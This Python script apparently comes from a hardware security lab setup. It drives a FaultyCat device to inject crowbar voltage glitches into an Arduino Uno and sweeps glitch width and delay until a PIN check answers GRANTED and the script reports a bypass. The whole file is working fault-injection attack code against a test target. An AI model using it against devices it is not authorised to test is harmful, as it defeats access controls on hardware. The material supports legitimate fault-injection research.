#!/usr/bin/env python3
"""Edge search around the Uno reset threshold.

At repeat=4, width 30 us -> DENIED and width 35 us -> reset. This script hammers
the 30-35 us band (and the 30-70 us gap axis) many times per point looking for
a GRANTED before the reset. Aborts cleanly if the FaultyCat stops answering.
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "src"))

import faultycat as fc  # noqa: E402
from faultycmd.core.framing import FrameTimeout  # noqa: E402


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--repeat", type=int, default=4)
    ap.add_argument("--widths", default="30000,31000,32000,33000,34000,35000")
    ap.add_argument("--delays", default="50")
    ap.add_argument("--trials", type=int, default=5)
    ap.add_argument("--out", default="runs/uno-crowbar-edge.jsonl")
    args = ap.parse_args()
    widths = [int(x) for x in args.widths.split(",")]
    delays = [int(x) for x in args.delays.split(",")]

    cat = fc.connect()
    cat.uart.open(baud=9600)
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    total = len(widths) * len(delays) * args.trials
    print(f"Uno edge: {total} intentos -> {out}", flush=True)
    n = 0
    try:
        with out.open("w") as fh:
            for w in widths:
                for d in delays:
                    for t in range(args.trials):
                        n += 1
                        cb = cat.crowbar
                        try:
                            cb.disarm()
                        except Exception:  # noqa: BLE001
                            pass
                        cb.trigger = fc.CrowbarTrigger.EXT_RISING
                        cb.output = fc.CrowbarOutput.HP
                        cb.delay_us = d
                        cb.width_ns = w
                        cb.repeat = args.repeat
                        try:
                            cb.arm()
                            cb.fire()
                        except (FrameTimeout, ConnectionError, OSError) as exc:
                            print(f"[{n}] FaultyCat lost: {type(exc).__name__}: {exc}", flush=True)
                            raise SystemExit(2)
                        cat.uart.reset_input()
                        cat.uart.write(b"P0000\n")
                        try:
                            line = cat.uart.read_until(b"\n", timeout=1.5).decode(
                                "utf-8", "replace"
                            ).strip()
                        except Exception:  # noqa: BLE001
                            line = ""
                        try:
                            cb.disarm()
                        except Exception:  # noqa: BLE001
                            pass

                        if "GRANTED" in line:
                            result = "granted"
                        elif "DENIED" in line:
                            result = "locked"
                        elif "READY" in line or "BOOT" in line:
                            result = "reset"
                        elif not line:
                            result = "crash"
                        else:
                            result = "success"
                        rec = {"n": n, "repeat": args.repeat, "width_ns": w,
                               "delay_us": d, "trial": t, "result": result,
                               "line": line[:40]}
                        fh.write(json.dumps(rec) + "\n")
                        fh.flush()
                        print(f"[{n}/{total}] w={w} d={d} t={t} -> {result} "
                              f"{line[:16]!r}", flush=True)
                        if result in ("granted", "success"):
                            print(f"BYPASS w={w} d={d} trial={t}", flush=True)
                            return
                        if result in ("reset", "crash"):
                            time.sleep(1.5)
                            cat.uart.reset_input()
    finally:
        try:
            cat.uart.close()
        except Exception:  # noqa: BLE001
            pass
        cat.close()


if __name__ == "__main__":
    main()
